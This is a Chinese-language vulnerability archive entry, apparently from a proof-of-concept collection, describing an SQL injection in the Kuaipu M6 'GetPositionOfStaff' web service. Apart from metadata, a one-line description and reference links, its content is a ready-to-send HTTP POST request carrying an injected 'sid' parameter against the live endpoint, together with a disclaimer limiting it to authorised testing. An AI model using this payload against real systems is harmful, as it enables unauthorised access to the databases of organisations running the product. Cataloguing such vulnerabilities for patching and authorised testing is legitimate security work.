---
title: 快普M6 GetPositionOfStaff存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: 快普M6
published: '2025-09-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10099.html
biupoc_url: https://poc.biu.life/ti/gZZRKrn7OQ2OFT17ymJS2rLkIvKGZTDTbV_wkHXgKCLqvNAR2xcaBfvd6kSbAE9JRrJelVyLu-s9XM9TlW01-6lhH1SoFnaxWee-
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://ddpoc.com/DVB-2025-10099.html
- https://cn-sec.com/archives/5109097.html
- https://www.gm7.org/archives/55858
- https://www.wlaqsys.com/archives/12787
- https://mrxn.net/jswz/kuaipu-WebService-StaffService-GetPositionOfStaff-sqli.html
- http://zone.ci/secarticles/wx/511050.html
- https://www.gm7.org/archives/54430
- https://www.wlaqsys.com/archives/category/web1/%E5%BF%AB%E6%99%AEm6
---

# 快普M6 GetPositionOfStaff存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gZZRKrn7OQ2OFT17ymJS2rLkIvKGZTDTbV_wkHXgKCLqvNAR2xcaBfvd6kSbAE9JRrJelVyLu-s9XM9TlW01-6lhH1SoFnaxWee-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：快普M6
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

快普M6 GetPositionOfStaff 存在SQL注入漏洞

## PoC

```http
POST /WebService/StaffService.asmx/GetPositionOfStaff HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

sid=-1/user
```

独立文件：[`pocs/2025/2025_快普m6-getpositionofstaff存在sql注入漏洞.http`](../../pocs/2025/2025_快普m6-getpositionofstaff存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10099.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://ddpoc.com/DVB-2025-10099.html
- https://cn-sec.com/archives/5109097.html
- https://www.gm7.org/archives/55858
- https://www.wlaqsys.com/archives/12787
- https://mrxn.net/jswz/kuaipu-WebService-StaffService-GetPositionOfStaff-sqli.html
- http://zone.ci/secarticles/wx/511050.html
- https://www.gm7.org/archives/54430
- https://www.wlaqsys.com/archives/category/web1/%E5%BF%AB%E6%99%AEm6
